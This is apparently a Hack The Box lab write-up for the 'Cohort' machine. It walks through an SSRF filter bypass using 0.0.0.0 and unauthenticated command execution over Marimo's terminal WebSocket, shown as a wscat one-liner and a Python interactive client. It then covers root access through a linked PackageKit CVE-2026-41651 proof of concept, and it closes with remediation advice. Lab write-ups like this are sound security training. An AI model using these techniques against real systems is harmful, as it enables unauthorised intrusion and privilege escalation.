
---
description: 'Difficulty: Easy | OS: Linux | Platform: Hack The Box'
---
![](images/011.png)
# HackTheBox - Cohort | SSRF, WebSocket RCE & PackageKit Privilege Escalation

## Machine Overview

Cohort is an Easy-level Linux machine that involves multiple stages of exploitation, starting with web application investigation and ending with local privilege escalation.

The initial foothold comes from a Server-Side Request Forgery (SSRF) vulnerability in a web application. By manipulating the source URL validation mechanism, it becomes possible to access internal services and discover a hidden Marimo notebook instance.

Further investigation reveals an unauthenticated WebSocket terminal vulnerability in the Marimo service, providing command execution as the `marimo` user.

For the final stage, local enumeration identifies an outdated PackageKit installation. Exploiting CVE-2026-41651 provides the path to root access.

**Techniques Covered:**
- Network Enumeration
- Virtual Host Discovery
- Server-Side Request Forgery (SSRF)
- WebSocket Exploitation
- Unauthenticated Remote Code Execution
- Linux Privilege Escalation
- PackageKit Vulnerability (CVE-2026-41651)

---

## 1. Network Reconnaissance

I began by scanning the target for open TCP ports. The objective was to identify the available services and determine which ones could provide an entry point.

```bash
iamwhoiam@iamwhoiam:~$ nmap -p- --min-rate 5000 TARGET_IP
```

The scan returned the following open ports:

```text
22/tcp   open  ssh
80/tcp   open  http
443/tcp  open  https
```

Next, I performed service detection on the discovered ports.

```bash
iamwhoiam@iamwhoiam:~$ nmap -sV -sC -p22,80,443 --min-rate 5000 TARGET_IP
```

An important observation was that HTTP redirected to:

```text
https://cohort.htb/
```

The TLS certificate also revealed two hostnames:

```text
cohort.htb
*.cohort.htb
```

The wildcard certificate suggested that additional subdomains might exist.

## 2. Configuring Hostnames

To access the website using its intended hostname, I added the domain to my local hosts file.

```bash
iamwhoiam@iamwhoiam:~$ echo "TARGET_IP cohort.htb" | sudo tee -a /etc/hosts
```

Later, another virtual host was discovered during internal service enumeration.

```bash
iamwhoiam@iamwhoiam:~$ echo "TARGET_IP nb-1be3782a8afd3ad5.cohort.htb" | sudo tee -a /etc/hosts
```

During testing, I also encountered tunnel fragmentation issues. Reducing the VPN interface MTU helped resolve the connectivity problem.

```bash
iamwhoiam@iamwhoiam:~$ sudo ip link set dev tun0 mtu 1300
```

## 3. Investigating the Web Application

After configuring the hostname, I explored the main website.

The application exposed a Client Insights portal with a feature that accepted a URL as the source of a report.

I inspected the HTML response and downloaded its JavaScript file to understand how the application handled user input.

```bash
iamwhoiam@iamwhoiam:~$ curl -k -i https://cohort.htb/portal.html
```

```bash
iamwhoiam@iamwhoiam:~$ curl -ks https://cohort.htb/assets/app.js -o app.js
```

Reviewing the JavaScript revealed that the application submitted a source URL to the backend, where the server fetched the supplied resource.

This behavior raised an interesting possibility: the backend might be vulnerable to SSRF if URL validation could be bypassed.

## 4. Mapping the API Endpoints

Before testing the suspected SSRF issue, I enumerated the API routes using FFUF.

```bash
iamwhoiam@iamwhoiam:~$ ffuf -k -u https://cohort.htb/api/FUZZ \
-w /usr/share/seclists/Discovery/Web-Content/common.txt \
-mc all -fc 404 -ac
```

One useful endpoint discovered during enumeration was:

```text
/api/health
```

I queried it directly:

```bash
iamwhoiam@iamwhoiam:~$ curl -k -i https://cohort.htb/api/health
```

The response confirmed that the backend service was running:

```json
{
  "ok": true,
  "service": "cohort-insights"
}
```

This confirmed the presence of a backend API associated with the Client Insights application.

## 5. SSRF Investigation

The report source URL feature became the main focus of my testing.

Initially, I tried accessing common loopback addresses:

```text
http://127.0.0.1/
http://localhost/
```

However, the application rejected these inputs.

I then tested an alternative address representation:

```text
http://0.0.0.0/
```

Unlike the previous attempts, this address passed the application's validation.

This demonstrated that the URL validation mechanism was not sufficiently robust.

### Internal Service Discovery

I used the SSRF functionality to request the internal `/status` endpoint.

The response exposed information about nginx's upstream configuration.

One particularly interesting entry was:

```text
nb-1be3782a8afd3ad5.cohort.htb -> 127.0.0.1:8888
```

This revealed an internal service running on port 8888 and provided the hostname of a previously unknown virtual host.

The discovery gave me a new direction for enumeration.

## 6. Discovering the Marimo Notebook

With the newly discovered hostname, I configured the virtual host locally and accessed it.

```bash
iamwhoiam@iamwhoiam:~$ curl -k -i https://nb-1be3782a8afd3ad5.cohort.htb/
```

The response revealed that the internal application was running Marimo.

Further inspection of the notebook source revealed its exact version:

```python
__generated_with = "0.20.4"
```

The installed version was Marimo `0.20.4`.

Researching the version revealed a security advisory describing a pre-authentication remote code execution vulnerability affecting the terminal WebSocket endpoint.

The vulnerability was fixed in Marimo `0.23.0`.

**Security advisory:**

[Marimo - GHSA-2679-6mx9-h9xc](https://github.com/marimo-team/marimo/security/advisories/GHSA-2679-6mx9-h9xc)

## 7. Exploiting the Unauthenticated WebSocket

The vulnerable endpoint was identified as:

```text
wss://nb-1be3782a8afd3ad5.cohort.htb/terminal/ws
```

The terminal WebSocket accepted connections without authentication.

To verify command execution, I used `wscat` to connect and execute an identity command.

```bash
iamwhoiam@iamwhoiam:~$ wscat -n -c \
wss://nb-1be3782a8afd3ad5.cohort.htb/terminal/ws \
-x $'id\n'
```

The server returned:

```text
uid=1000(marimo) gid=1000(marimo) groups=1000(marimo)
```

This confirmed that arbitrary commands could be executed through the WebSocket connection without authentication.

The commands were executed in the security context of the `marimo` account.

## 8. Establishing Interactive Terminal Access

To make the WebSocket easier to use, I created a small Python client.

The script establishes a WebSocket connection, receives output in a separate thread, and forwards commands entered through the terminal.

**File: `wsclient.py`**

```python
import ssl
import sys
import threading
import websocket

url = "wss://nb-1be3782a8afd3ad5.cohort.htb/terminal/ws"

ws = websocket.create_connection(
    url,
    sslopt={"cert_reqs": ssl.CERT_NONE}
)

def receive():
    while True:
        try:
            data = ws.recv()

            if isinstance(data, bytes):
                data = data.decode(errors="replace")

            print(data, end="")

        except Exception:
            break

threading.Thread(target=receive, daemon=True).start()

for line in sys.stdin:
    ws.send(line.rstrip("\n") + "\n")
```

I executed the script from my attacking machine:

```bash
iamwhoiam@iamwhoiam:~$ python3 wsclient.py
```

The connection provided an interactive command interface:

```text
marimo@cohort:~$
```

### Retrieving the User Flag

Once inside the machine, I inspected the home directory.

```bash
marimo@cohort:~$ ls
```

The notebook files were also available locally. I checked the notebook source again to verify the application version.

```bash
marimo@cohort:~$ cat notebooks/retention.py
```

The user flag was available in the home directory.

```bash
marimo@cohort:~$ cat user.txt
```

## 9. Local Privilege Escalation Enumeration

With access as `marimo`, I moved on to local privilege escalation.

I first checked the account's identity and sudo permissions.

```bash
marimo@cohort:~$ id
marimo@cohort:~$ whoami
marimo@cohort:~$ sudo -n -l
```

There was no useful passwordless sudo configuration.

I then inspected installed packages, focusing on PackageKit.

```bash
marimo@cohort:~$ pkcon --version
```

To obtain more detailed package information:

```bash
marimo@cohort:~$ dpkg-query -W -f='${Package} ${Version}\n' packagekit
```

```bash
marimo@cohort:~$ dpkg -l packagekit
```

I also checked whether the package had been placed on hold:

```bash
marimo@cohort:~$ apt-mark showhold
```

The installed version was:

```text
packagekit 1.2.8-2ubuntu1.2
```

The package status showed that PackageKit was installed and held.

Comparing this version against the Ubuntu security advisory revealed that the installed revision was older than the fixed revision listed for Ubuntu 24.04.

The fixed revision referenced in the lab notes was:

```text
1.2.8-2ubuntu1.5
```

This made PackageKit a promising privilege escalation target.

**Security reference:**

[Ubuntu - CVE-2026-41651](https://ubuntu.com/security/CVE-2026-41651)

## 10. Root Access Through PackageKit

Further investigation identified CVE-2026-41651 as the relevant PackageKit vulnerability.

The issue involves a transaction race condition that can allow a local unprivileged user to perform package installation operations with elevated privileges.

The proof-of-concept used during this lab was available here:

https://github.com/Vozec/CVE-2026-41651

I transferred the PoC executable to the target and executed it from the `marimo` account.

After successful exploitation, I verified the effective privileges.

```bash
marimo@cohort:~$ id
marimo@cohort:~$ whoami
```

Finally, I checked for the root flag:

```bash
marimo@cohort:~$ cat /root/root.txt
```

This completed the privilege escalation stage and provided root access.

---
![](images/021.png)
## 11. Attack Path Summary

The complete exploitation process can be represented as follows:

```text
Initial Port Scanning
        |
        v
HTTPS Client Insights Portal
        |
        v
Source URL Validation
        |
        v
SSRF Filter Bypass (0.0.0.0)
        |
        v
Internal /status Information Disclosure
        |
        v
Hidden Marimo Virtual Host Discovery
        |
        v
Marimo 0.20.4
        |
        v
Unauthenticated WebSocket RCE
        |
        v
Shell Access as marimo
        |
        v
PackageKit Version Enumeration
        |
        v
CVE-2026-41651
        |
        v
Root Access
```

## 12. Security Lessons & Remediation

This machine highlights several security weaknesses that can combine to compromise an entire Linux system.

**SSRF Protection**
- Validate URLs using reliable IP address parsing.
- Resolve DNS names before applying network restrictions.
- Reject loopback, private, and other restricted destinations.
- Revalidate destinations after redirects.

**WebSocket Security**
- Require authentication before accepting terminal connections.
- Apply proper authorization to sensitive endpoints.
- Restrict access to internal administrative services.

**Marimo Security**
- Upgrade vulnerable Marimo installations to a patched version.
- Avoid exposing notebook terminal functionality to unauthenticated users.

**Package Management**
- Apply security updates regularly.
- Avoid keeping vulnerable packages on hold.
- Monitor installed package versions against vendor security advisories.

---

## Final Thoughts

Cohort demonstrates how multiple weaknesses can be chained together to achieve complete system compromise.

The initial SSRF vulnerability exposed an internal notebook service. The vulnerable WebSocket endpoint then provided an initial shell, while the outdated PackageKit installation supplied the final privilege escalation opportunity.

The most important lesson from this machine is that internal services and local system components require the same level of security attention as publicly exposed applications.

**Machine:** Cohort  
**Difficulty:** Easy  
**Operating System:** Linux  
**Initial Access:** SSRF + WebSocket RCE  
**Privilege Escalation:** PackageKit - CVE-2026-41651  
**Final Access:** root
